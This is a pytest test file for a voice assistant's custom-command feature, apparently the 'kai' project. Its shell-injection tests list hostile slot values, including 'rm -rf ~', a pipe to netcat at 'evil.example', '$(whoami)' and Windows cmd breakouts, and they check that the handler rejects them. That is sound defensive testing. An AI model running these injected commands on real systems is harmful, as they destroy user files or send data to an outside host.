import pytest

from kai.actions import custom
from kai.actions.registry import ActionRegistry
from kai.intent import Context


def test_say_command():
    registry = ActionRegistry()
    n = custom.register(registry, [{"phrase": "hello there", "say": "General Kenobi"}])
    assert n == 1
    reply = registry.execute("hello there", Context({}))
    assert reply == "General Kenobi"


def test_run_command_with_slot(monkeypatch):
    calls = {}

    class FakeResult:
        stdout = "ok\n"
        stderr = ""

    def fake_run(cmd, **kwargs):
        calls["cmd"] = cmd
        return FakeResult()

    monkeypatch.setattr(custom.subprocess, "run", fake_run)
    registry = ActionRegistry()
    custom.register(registry, [{"phrase": "ping {host}", "run": "ping -n 1 {host}"}])
    reply = registry.execute("ping example.com", Context({}))
    assert calls["cmd"] == "ping -n 1 example.com"
    assert reply == "ok"


def test_open_command(monkeypatch):
    opened = []
    monkeypatch.setattr(custom, "launch", lambda target: opened.append(target))
    registry = ActionRegistry()
    custom.register(registry, [{"phrase": "open my notes", "open": "C:/notes.md"}])
    registry.execute("open my notes", Context({}))
    assert opened == ["C:/notes.md"]


def test_invalid_entries_skipped():
    registry = ActionRegistry()
    n = custom.register(registry, [
        {"phrase": "no action"},                          # missing action
        {"run": "whoami"},                                # missing phrase
        {"phrase": "two", "run": "a", "say": "b"},        # ambiguous
        {"phrase": "valid", "say": "yes"},
    ])
    assert n == 1


# ------------------------------------------------ shell injection guard


def _capture_run(monkeypatch):
    calls = []

    class FakeResult:
        stdout = "ok\n"
        stderr = ""

    monkeypatch.setattr(
        custom.subprocess, "run", lambda cmd, **kw: calls.append(cmd) or FakeResult()
    )
    return calls


@pytest.mark.parametrize(
    "hostile",
    [
        "x; rm -rf ~",
        "x && calc",
        "x & calc",
        "x | nc evil.example 4444",
        "$(whoami)",
        "`id`",
        "x > ~/.bashrc",
        "x\nrm -rf ~",
        "%USERPROFILE%",
        'x" & calc & "',
        "x ^& calc",
        "!cmd!",
        "-rf",
    ],
)
def test_run_refuses_slot_values_that_reach_the_shell(monkeypatch, hostile):
    calls = _capture_run(monkeypatch)
    handler = custom._make_handler("run", "ping -n 1 {host}")
    with pytest.raises(custom.UnsafeSlotValue):
        handler({"host": hostile}, Context({}))
    assert calls == []


@pytest.mark.parametrize(
    "benign", ["example.com", "192.168.0.1", "my server", "user@host:22", "café", "c++", "a/b_c=d"]
)
def test_run_keeps_ordinary_slot_values_unchanged(monkeypatch, benign):
    calls = _capture_run(monkeypatch)
    handler = custom._make_handler("run", "ping -n 1 {host}")
    assert handler({"host": benign}, Context({})) == "ok"
    assert calls == [f"ping -n 1 {benign}"]


def test_run_without_slots_keeps_full_shell_syntax(monkeypatch):
    calls = _capture_run(monkeypatch)
    registry = ActionRegistry()
    custom.register(registry, [{"phrase": "api pods", "run": "kubectl get pods | grep api && echo done"}])
    registry.execute("api pods", Context({}))
    assert calls == ["kubectl get pods | grep api && echo done"]


def test_spoken_injection_end_to_end(monkeypatch):
    from kai.app import KaiApp
    from kai.config import DEFAULTS

    calls = _capture_run(monkeypatch)
    app = KaiApp(
        config={**DEFAULTS, "plugins": {"enabled": False},
                "commands": [{"phrase": "ping {host}", "run": "ping -n 1 {host}"}]},
        enable_tts=False,
    )
    reply = app.respond("ping example.com&calc")  # "&" between words survives normalize
    assert calls == []
    assert "won't pass to a shell" in reply


def test_launcher_refuses_cmd_breakout_on_windows(monkeypatch):
    from kai.actions import launcher

    popen = []
    monkeypatch.setattr(launcher.sys, "platform", "win32")
    monkeypatch.setattr(launcher.shutil, "which", lambda name: None)
    monkeypatch.setattr(launcher.subprocess, "Popen", lambda *a, **kw: popen.append(a))
    with pytest.raises(ValueError):
        launcher.launch('notepad" & calc & "')
    with pytest.raises(ValueError):
        launcher.launch("%COMSPEC%")
    launcher.launch("notepad++")
    assert popen == [('start "" "notepad++"',)]
